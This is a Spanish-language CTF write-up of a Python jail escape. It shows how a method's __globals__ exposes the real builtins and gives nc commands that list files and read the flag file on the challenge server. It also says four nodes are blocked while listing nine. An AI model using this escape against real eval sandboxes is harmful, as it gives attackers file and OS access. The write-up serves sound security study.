# Bakom Lås Och Orm

**Categoría:** Explotación / Python jail · **Servicio:** `nc challs.crate.nu 31729`

Básicamente es una "calculadora segura" en Python que te deja meter una expresión de máximo 80 caracteres, la pasa por `ast.parse`, prohíbe cuatro nodos típicos y luego la evalúa con un `SAFE_BUILTINS` recortado. El chiste es que no bloquearon ni atributos ni llamadas ni corchetes, y además te dejan un objeto global `prison` ahí tirado que apunta directo al módulo principal.

## 1. Qué bloquea el sandbox

Mirando cómo responde el servicio:

- Parsea la entrada con `ast.parse`.
- **Bloquea** los nodos `Import`, `Assign`, `FunctionDef`, `ClassDef`, `While`, `For`, `With`, `Try` y `Lambda`.
- Corre `eval()` con `SAFE_BUILTINS = {abs, len, sum, min, max, sorted, getattr, range}`.
- **No bloquea** `Attribute`, `Call` ni `Subscript`.
- Expone el objeto global `prison` (instancia de `Prison`, definida en `__main__`).

## 2. Cómo salir sin complicarse

Cualquier método definido en `__main__` guarda el diccionario global real en `__globals__`, y ahí dentro siempre vive el `__builtins__` de verdad. El `SAFE_BUILTINS` solo afecta al `eval()`, no toca los globales del módulo. Así que con esto ya tienes acceso completo y sobra espacio dentro de los 80 caracteres:

```text
prison.__init__.__globals__['__builtins__']
```

Con eso ya puedes usar `__import__('os')` o `open(...)` sin pelearse con nada más.

## 3. Prueba en terminal (listado y lectura)

Primero miré qué había en `/home/ctf` para no ir a ciegas, vi `old_logs.txt` y lo leí de una tirada (66 caracteres en total):

![Terminal transparente (fondo waifu): prueba en Python jail](/capturas/waifu_rainy.jpg)

```console
~/ctf/bakom-las-och-orm $ printf "prison.__init__.__globals__['__builtins__'].__import__('os').listdir('.')\n" | nc challs.crate.nu 31729
> ['calc_history.txt', 'jail.py', 'logs.txt', 'old_logs.txt']

~/ctf/bakom-las-och-orm $ printf "prison.__init__.__globals__['__builtins__'].open('old_logs.txt').read()\n" | nc challs.crate.nu 31729
> cratectf{...}
```

También hay otra ruta más pesada usando `prison.calc.debugger.show_logs(index)` que te da carácter a carácter de la primera línea hasta que salta `IndexError`, pero pudiendo leer el archivo entero de golpe con `open`, ni me molesté en hacer bucle.

## Comprobación

Confirmado en la plataforma: leyendo `old_logs.txt` sale la flag `cratectf{...}` (censurada aquí).
